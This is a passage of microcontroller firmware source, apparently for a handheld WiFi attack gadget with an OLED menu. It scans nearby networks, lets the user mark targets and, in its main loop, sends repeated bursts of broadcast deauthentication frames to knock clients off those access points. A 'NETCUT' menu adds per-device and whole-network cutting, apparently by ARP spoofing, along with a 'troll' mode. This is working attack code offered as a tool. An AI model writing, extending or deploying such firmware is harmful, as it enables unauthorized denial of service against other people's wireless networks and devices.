  if (wifi_scan_networks(scanHandler, NULL) != RTW_SUCCESS) { scr = SCR_MENU; return; }

  uint32_t t0 = millis();
  while (!scanDone && millis() - t0 < 7000) {
    drawScan();
    delay(30);
  }
  delay(150);

  for (size_t i = 1; i < targets.size(); i++) {
    Target k = targets[i];
    int j = (int)i - 1;
    while (j >= 0 && targets[j].rssi < k.rssi) { targets[j + 1] = targets[j]; j--; }
    targets[j + 1] = k;
  }

  marked.assign(targets.size(), false);
  buildView();

  if (view.empty()) {
    scr = SCR_NOAP;
    uint32_t t1 = millis();
    while (millis() - t1 < 1500) { drawNoAP(); delay(30); }
    scr = SCR_MENU;
    cursor = 0;
    return;
  }
  scr = SCR_LIST;
}

void startAttack(std::vector<uint8_t> list) {
  if (list.empty()) return;
  attackList = list;
  curIdx = 0; packets = 0; running = true;
  scr = SCR_ATTACK;
}

void stopAttack() {
  running = false;
  attackList.clear();
  scr = SCR_LIST;
}

void haltAttack() {
  running = false;
  attackList.clear();
}

/* ---------------- Setup ---------------- */
void setup() {
#if USE_BOOT_BACK
  pinMode(BTN_BACK, INPUT_PULLUP);
#else
  Serial.begin(115200);
#endif

  pinMode(BTN_UP,   INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_SEL,  INPUT_PULLUP);

  u8g2.begin();
  u8g2.setContrast(200);

  WiFi.enableConcurrent();
  WiFi.status();

  uint32_t t0 = millis();
  while (millis() - t0 < 1800) drawSplash();

  scr = SCR_MENU;
}

/* ---------------- Loop ---------------- */
void loop() {
  int b = readButtons();

  switch (scr) {
    case SCR_MENU:
      if (b == BTN_UP   && cursor > 0) cursor--;
      if (b == BTN_DOWN && cursor < 5) cursor++;
      if (b == BTN_SEL) {
        if (cursor == 0) { pickMode = false; startScan(); }
        else if (cursor == 1) {
          if (targets.empty()) startScan();
          if (scr == SCR_LIST && !view.empty()) startAttack(view);
        }
        else if (cursor == 2) stopAttack();
        else if (cursor == 3) { scr = SCR_NC; cursor = 0; }
        else if (cursor == 4) {
          band = (Band)((band + 1) % 3);
          if (!targets.empty()) { int mc = cursor; buildView(); cursor = mc; }
        }
        else scr = SCR_INFO;
      }
      break;

    case SCR_LIST:
      if (view.empty()) { scr = pickMode ? SCR_NC : SCR_MENU; cursor = 0; break; }
      if (b == BTN_UP && cursor > 0) {
        cursor--;
        if (cursor < top) top = cursor;
      }
      if (b == BTN_DOWN && cursor < (int)view.size() - 1) {
        cursor++;
        if (cursor >= top + ROWS) top = cursor - ROWS + 1;
      }
      if (b == BTN_SEL) {
        if (pickMode) {
          pendingSSID = targets[view[cursor]].ssid;
          connCh = targets[view[cursor]].ch;
          pw = ""; chPos = 1;
          scr = SCR_PASS;
        } else {
          marked[view[cursor]] = !marked[view[cursor]];
        }
      }
      if (b == BTN_SEL_LONG && !pickMode) {
        std::vector<uint8_t> sel;
        for (size_t i = 0; i < view.size(); i++)
          if (marked[view[i]]) sel.push_back(view[i]);
        startAttack(sel.empty() ? view : sel);
      }
      if (b == BTN_BACK_EV) { scr = pickMode ? SCR_NC : SCR_MENU; cursor = 0; }
      break;

    case SCR_ATTACK:
      if (b == BTN_SEL || b == BTN_BACK_EV) stopAttack();
      if (b == BTN_UP)   rsnPos = (rsnPos + 1) % RSN_CNT;
      if (b == BTN_DOWN) rsnPos = (rsnPos + RSN_CNT - 1) % RSN_CNT;
      break;

    /* === NETCUT: navigasi === */
    case SCR_NC:
      if (b == BTN_UP   && cursor > 0) cursor--;
      if (b == BTN_DOWN && cursor < 4) cursor++;
      if (b == BTN_SEL) {
        if (cursor == 0) startNetScan();
        else if (cursor == 1) cutAll();
        else if (cursor == 2) healAll();
        else if (cursor == 3) trollIdx = (trollIdx + 1) % TROLL_N;
        else { scr = SCR_MENU; cursor = 3; }
      }
      if (b == BTN_BACK_EV) { scr = SCR_MENU; cursor = 3; }
      break;

    case SCR_PASS:
      if (b == BTN_UP)   chPos = (chPos + 1) % CHARSET_N;
      if (b == BTN_DOWN) chPos = (chPos + CHARSET_N - 1) % CHARSET_N;
      if (b == BTN_SEL && pw.length() < 63) pw += CHARSET[chPos];
      if (b == BTN_SEL_LONG) { tryConnect(); if (WiFi.status() == WL_CONNECTED) scanDevices(); }
      if (b == BTN_BACK_EV) {
        if (pw.length()) pw.remove(pw.length() - 1);
        else { scr = SCR_LIST; pickMode = true; }
      }
      break;

    case SCR_DEVLIST:
      if (devices.empty()) { scr = SCR_NC; cursor = 0; break; }
      if (b == BTN_UP && devCursor > 0) {
        devCursor--;
        if (devCursor < devTop) devTop = devCursor;
      }
      if (b == BTN_DOWN && devCursor < (int)devices.size() - 1) {
        devCursor++;
        if (devCursor >= devTop + ROWS) devTop = devCursor - ROWS + 1;
      }
      if (b == BTN_SEL) {
        Device &d = devices[devCursor];
        if (d.cut) healDevice(d);
        else cutDevice(d);
      }
      if (b == BTN_SEL_LONG) cutDevice(devices[devCursor]);
      if (b == BTN_BACK_EV) { scr = SCR_NC; cursor = 0; }
      break;
    /* === /NETCUT === */

    case SCR_INFO:
      if (b) { scr = SCR_MENU; cursor = 0; }
      break;

    default: break;
  }

  arpTick();

  switch (scr) {
    case SCR_MENU:    drawMenu();    break;
    case SCR_SCAN:    drawScan();    break;
    case SCR_LIST:    drawList();    break;
    case SCR_ATTACK:  drawAttack();  break;
    case SCR_INFO:    drawInfo();    break;
    case SCR_NC:      drawNcMenu();  break;
    case SCR_PASS:    drawPass();    break;
    case SCR_CONN:    drawConn();    break;
    case SCR_DEVSCAN: drawDevScan(); break;
    case SCR_DEVLIST: drawDevList(); break;
    default: break;
  }

  if (running && !attackList.empty()) {
    Target &t = targets[attackList[curIdx]];
    wext_set_channel(WLAN0_NAME, t.ch);
    delay(1);
    for (int i = 0; i < BURST; i++) {
      wifi_tx_deauth_frame(t.bssid, (void *)BCAST, REASONS[rsnPos]);
      delayMicroseconds(700);
    }
    packets += BURST;
    curIdx++;
    if (curIdx >= attackList.size()) curIdx = 0;
  }

  delay(10);
}
